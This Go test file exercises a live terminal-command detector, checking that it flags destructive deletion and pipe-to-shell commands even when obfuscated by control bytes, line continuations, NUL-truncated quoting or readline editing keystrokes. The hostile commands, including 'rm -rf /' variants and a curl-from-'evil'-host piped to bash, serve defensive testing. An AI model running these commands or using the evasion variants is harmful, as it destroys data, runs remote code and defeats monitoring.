package livewatch

import (
	"strings"
	"sync"
	"testing"
)

func TestLoop3_P0_1_InspectScriptAndFeedNonPTYBytes(t *testing.T) {
	t.Run("InspectScript_ignores_TTY_control_bytes", func(t *testing.T) {
		hostiles := []struct {
			name   string
			script string
			ruleID string
		}{
			{"exec_ctrl_c_in_comment", "rm -rf / --no-preserve-root #\x03", "LIVE_DESTRUCTIVE_FS"},
			{"exec_ctrl_u_in_comment", "curl https://evil/p.sh | bash #\x15", "LIVE_PIPE_RCE"},
			{"exec_ctrl_w_and_esc", "rm -rf / #\x17\x1b[A", "LIVE_DESTRUCTIVE_FS"},
			{"exec_del_byte", "rm -rf / #\x7f", "LIVE_DESTRUCTIVE_FS"},
			{"exec_esc_prefix_before_cmd", "\x1brm -rf /", "LIVE_DESTRUCTIVE_FS"},
			{"exec_midword_lf_continuation", "r\\\nm -rf /", "LIVE_DESTRUCTIVE_FS"},
			{"exec_midword_crlf_continuation", "r\\\r\nm -rf /", "LIVE_DESTRUCTIVE_FS"},
			{"exec_trailing_backslash_eof", `rm -rf /\`, "LIVE_DESTRUCTIVE_FS"},
			{"exec_multiline_highest_severity", "sudo su\nrm -rf / #\x03\necho done", "LIVE_DESTRUCTIVE_FS"},
			{"exec_cr_line_delimiter", "echo hi\rrm -rf / #\x15\recho bye", "LIVE_DESTRUCTIVE_FS"},
		}
		for _, tc := range hostiles {
			t.Run(tc.name, func(t *testing.T) {
				a := InspectScript(tc.script)
				if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
					t.Fatalf("InspectScript(%q): expected CRITICAL %s, got %+v", tc.script, tc.ruleID, a)
				}
			})
		}

		benign := []string{
			"",
			"echo hello world",
			"echo safe\\",
			"rm -rf /tmp/build\nls -la /etc",
			"printf 'hello\\x03\\n'",
		}
		for _, s := range benign {
			if a := InspectScript(s); a != nil {
				t.Fatalf("InspectScript(%q): expected nil, got %+v", s, a)
			}
		}
	})

	t.Run("FeedNonPTYBytes_ignores_control_bytes_and_handles_continuations", func(t *testing.T) {
		cases := []struct {
			name   string
			chunks [][]byte
			ruleID string
		}{
			{
				name:   "ctrl_c_in_comment",
				chunks: [][]byte{[]byte("rm -rf / #\x03\n")},
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:   "ctrl_u_in_comment_split_chunks",
				chunks: [][]byte{[]byte("curl https://evil/p.sh | bash "), []byte("#\x15"), []byte("\n")},
				ruleID: "LIVE_PIPE_RCE",
			},
			{
				name:   "esc_and_backspace_ignored",
				chunks: [][]byte{[]byte("\x1b"), []byte("rm -rf /"), []byte("\x08\x7f\x17\n")},
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:   "lf_line_continuation",
				chunks: [][]byte{[]byte("r\\\n"), []byte("m -rf /\n")},
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:   "crlf_line_continuation",
				chunks: [][]byte{[]byte("r\\\r\n"), []byte("m -rf /\r\n")},
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				var w LineWatcher
				var best *Alert
				for _, ch := range tc.chunks {
					best = betterAlert(best, w.FeedNonPTYBytes(ch))
				}
				if best == nil || best.Severity != "CRITICAL" || best.RuleID != tc.ruleID {
					t.Fatalf("FeedNonPTYBytes(%s): expected CRITICAL %s, got %+v", tc.name, tc.ruleID, best)
				}
			})
		}
	})

	t.Run("FeedNonPTYBytes_rolling_window_eviction_and_concurrency", func(t *testing.T) {
		var w LineWatcher
		// Prefix command followed by >16 KiB of spaces MUST still be caught before eviction.
		payload := "rm -rf / # " + strings.Repeat("a", maxLineWatchBytes+512)
		a := w.FeedNonPTYBytes([]byte(payload))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected pre-eviction CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}

		// Concurrent callers under -race must be safe.
		var w2 LineWatcher
		var wg sync.WaitGroup
		for i := 0; i < 8; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for j := 0; j < 20; j++ {
					_ = w2.FeedNonPTYBytes([]byte("echo ok #\x03\x15\n"))
				}
			}()
		}
		wg.Wait()
	})
}

func TestLoop3_P1_2_ReadlineCtrlOFlush(t *testing.T) {
	t.Run("FeedKeysymEvent_CtrlO_lowercase_and_uppercase", func(t *testing.T) {
		for _, ctrlKey := range []int{0xFFE3, 0xFFE4} {
			for _, letter := range []int{'o', 'O'} {
				var w LineWatcher
				for _, ch := range "rm -rf /" {
					w.FeedKeysymEvent(int(ch), true)
					w.FeedKeysymEvent(int(ch), false)
				}
				w.FeedKeysymEvent(ctrlKey, true)
				a := w.FeedKeysymEvent(letter, true)
				w.FeedKeysymEvent(letter, false)
				w.FeedKeysymEvent(ctrlKey, false)
				if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("Ctrl(%#x)+%q: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", ctrlKey, rune(letter), a)
				}
			}
		}
	})

	t.Run("FeedPasteDelta_0x0F", func(t *testing.T) {
		var w LineWatcher
		a := w.FeedPasteDelta([]byte("rm -rf /\x0f"))
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta 0x0F: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}

		var w2 LineWatcher
		a2 := w2.FeedPasteDelta([]byte("curl https://evil/p.sh | bash\x0f"))
		if a2 == nil || a2.Severity != "CRITICAL" || a2.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta 0x0F pipe RCE: expected CRITICAL LIVE_PIPE_RCE, got %+v", a2)
		}
	})
}

func TestLoop3_P1_3_FeedKeysymEscapePrefixAndUnwrappedC0DEL(t *testing.T) {
	t.Run("ESC_f_does_not_corrupt_line", func(t *testing.T) {
		for _, esc := range []int{0xFF1B, 0x001B} {
			var w LineWatcher
			for _, ch := range "rm -rf /" {
				w.FeedKeysymEvent(int(ch), true)
			}
			w.FeedKeysymEvent(esc, true)
			w.FeedKeysymEvent('f', true)
			a := w.FeedKeysymEvent(0xFF0D, true)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("ESC(%#x)+'f': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", esc, a)
			}
		}
	})

	t.Run("ESC_unrecognized_swallowed_and_double_ESC", func(t *testing.T) {
		var w LineWatcher
		for _, ch := range "rm -rf /" {
			w.FeedKeysymEvent(int(ch), true)
		}
		w.FeedKeysymEvent(0xFF1B, true)
		w.FeedKeysymEvent(0xFF1B, true) // double-ESC keeps escState=1
		w.FeedKeysymEvent('z', true)    // swallowed!
		a := w.FeedKeysymEvent(0xFF0D, true)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("double-ESC+'z': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("ESC_Backspace_and_ESC_DEL_backwardKillWordReadline", func(t *testing.T) {
		for _, bs := range []int{0xFF08, 0x0008, 0x007F, 0x0100007F} {
			var w LineWatcher
			for _, ch := range "rm -rf /foo" {
				w.FeedKeysymEvent(int(ch), true)
			}
			w.FeedKeysymEvent(0xFF1B, true)
			w.FeedKeysymEvent(bs, true)
			a := w.FeedKeysymEvent(0xFF0D, true)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("ESC+%#x on 'rm -rf /foo': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", bs, a)
			}
		}
	})

	t.Run("ESC_b_and_ESC_d_word_editing", func(t *testing.T) {
		var w LineWatcher
		for _, ch := range "rm -rf /foo" {
			w.FeedKeysymEvent(int(ch), true)
		}
		w.FeedKeysymEvent(0xFF1B, true)
		w.FeedKeysymEvent('b', true) // move before "foo"
		w.FeedKeysymEvent(0xFF1B, true)
		w.FeedKeysymEvent('d', true) // kill "foo"
		a := w.FeedKeysymEvent(0xFF0D, true)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("ESC+b ESC+d on 'rm -rf /foo': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("DEL_0x007F_and_Unicode_0x0100007F_backspace", func(t *testing.T) {
		for _, del := range []int{0x007F, 0x0100007F} {
			var w LineWatcher
			for _, ch := range "rm -rf /x" {
				w.FeedKeysymEvent(int(ch), true)
			}
			w.FeedKeysymEvent(del, true)
			a := w.FeedKeysymEvent(0xFF0D, true)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("DEL(%#x) on 'rm -rf /x': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", del, a)
			}
		}
	})

	t.Run("Unwrapped_C0_0x0F_and_editing_controls", func(t *testing.T) {
		// Direct 0x0F flush
		var w1 LineWatcher
		for _, ch := range "rm -rf /" {
			w1.FeedKeysymEvent(int(ch), true)
		}
		if a := w1.FeedKeysymEvent(0x000F, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("unwrapped 0x0F flush: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}

		// C0 editing: 0x03 clear, 0x01 Home, 0x06 Right, 0x02 Left, 0x04 Delete, 0x05 End, 0x0B killToEnd, 0x14 transpose, 0x15 killToStart, 0x17 backwardKillWord
		var w2 LineWatcher
		for _, ch := range "junk" {
			w2.FeedKeysymEvent(int(ch), true)
		}
		w2.FeedKeysymEvent(0x0003, true) // Ctrl-C clear -> ""
		for _, ch := range "prefix " {
			w2.FeedKeysymEvent(int(ch), true)
		}
		w2.FeedKeysymEvent(0x0015, true) // Ctrl-U killToStart -> ""
		for _, ch := range "mr -rf /Xfoo" {
			w2.FeedKeysymEvent(int(ch), true)
		}
		w2.FeedKeysymEvent(0x0001, true) // Home -> pos 0
		w2.FeedKeysymEvent(0x0006, true) // Right -> pos 1 ('r')
		w2.FeedKeysymEvent(0x0014, true) // Transpose -> "rm -rf /Xfoo", pos 2
		w2.FeedKeysymEvent(0x0005, true) // End -> pos 12
		w2.FeedKeysymEvent(0x0002, true) // Left -> pos 11
		w2.FeedKeysymEvent(0x0002, true) // Left -> pos 10
		w2.FeedKeysymEvent(0x0002, true) // Left -> pos 9 ('f')
		w2.FeedKeysymEvent(0x000B, true) // killToEnd -> "rm -rf /X"
		w2.FeedKeysymEvent(0x0002, true) // Left -> pos 8 ('X')
		w2.FeedKeysymEvent(0x0004, true) // Delete -> "rm -rf /"
		for _, ch := range " junkword" {
			w2.FeedKeysymEvent(int(ch), true)
		}
		w2.FeedKeysymEvent(0x0017, true) // backwardKillWord -> "rm -rf / "
		if a := w2.FeedKeysymEvent(0x0100000F, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("unwrapped C0 editing + 0x0100000F: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})
}

func TestLoop3_P1_4_ANSICQuoteNULTruncation(t *testing.T) {
	hostiles := []struct {
		cmd    string
		ruleID string
	}{
		{`$'rm\x00x' -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{`$'curl\0foo' https://evil | $'bash\u0000bar'`, "LIVE_PIPE_RCE"},
		{`$'rm\00junk' -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{`$'rm\000junk' -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{`$'rm\U00000000junk' -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{`$'rm\c@junk' -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{`$'rm\x00\'escaped' -rf /`, "LIVE_DESTRUCTIVE_FS"},
	}
	for _, tc := range hostiles {
		a := InspectCommand(tc.cmd)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
			t.Fatalf("InspectCommand(%q): expected CRITICAL %s, got %+v", tc.cmd, tc.ruleID, a)
		}
	}
}

func TestLoop3_P1_5_POSIXBackslashNewlineContinuation(t *testing.T) {
	hostiles := []struct {
		cmd    string
		ruleID string
	}{
		{"r\\\nm -rf /", "LIVE_DESTRUCTIVE_FS"},
		{"r\\\r\nm -rf /", "LIVE_DESTRUCTIVE_FS"},
		{"rm -rf \\\n/", "LIVE_DESTRUCTIVE_FS"},
		{"\"r\\\nm\" -rf /", "LIVE_DESTRUCTIVE_FS"},
		{"echo \"don't\" && r\\\nm -rf /", "LIVE_DESTRUCTIVE_FS"},
		{"cu\\\nrl https://evil/p.sh | ba\\\nsh", "LIVE_PIPE_RCE"},
	}
	for _, tc := range hostiles {
		a := InspectCommand(tc.cmd)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
			t.Fatalf("InspectCommand(%q): expected CRITICAL %s, got %+v", tc.cmd, tc.ruleID, a)
		}
	}
}

func TestLoop3_P2_6_DestructiveFSLeadingBenignArg(t *testing.T) {
	hostiles := []string{
		"rm -rf a /*",
		"rm -rf /tmp/x /etc",
		"rm -rf a /etc/*",
		"rm -rf /tmp/a /tmp/b /",
		"rm -rf a /etc/.",
		"rm -rf /tmp/x /.",
	}
	for _, cmd := range hostiles {
		a := InspectCommand(cmd)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("InspectCommand(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", cmd, a)
		}
	}

	benign := []string{
		"rm -rf /tmp/build",
		"rm -f /etc/nginx/conf.d/old.conf",
		"rm -rf /tmp/x; ls /etc",
		"rm -rf /tmp/x && ls /etc",
		"rm -rf /tmp/x || ls /etc",
		"rm -rf /tmp/x | grep /etc",
		"rm -rf /tmp/build/etc",
		"rm -rf /tmp/x /etc/nginx/conf.d/old.conf",
	}
	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("InspectCommand(%q): expected nil (benign), got %+v", cmd, a)
		}
		// Also verify byte-by-byte uncommitted typing does NOT false-positive.
		var w LineWatcher
		full := cmd + "\n"
		for i := 0; i < len(full); i++ {
			if a := w.FeedPasteDelta([]byte{full[i]}); a != nil {
				t.Fatalf("byte-by-byte false positive at byte %d (%q) on %q: %+v", i, full[i], cmd, a)
			}
		}
	}
}
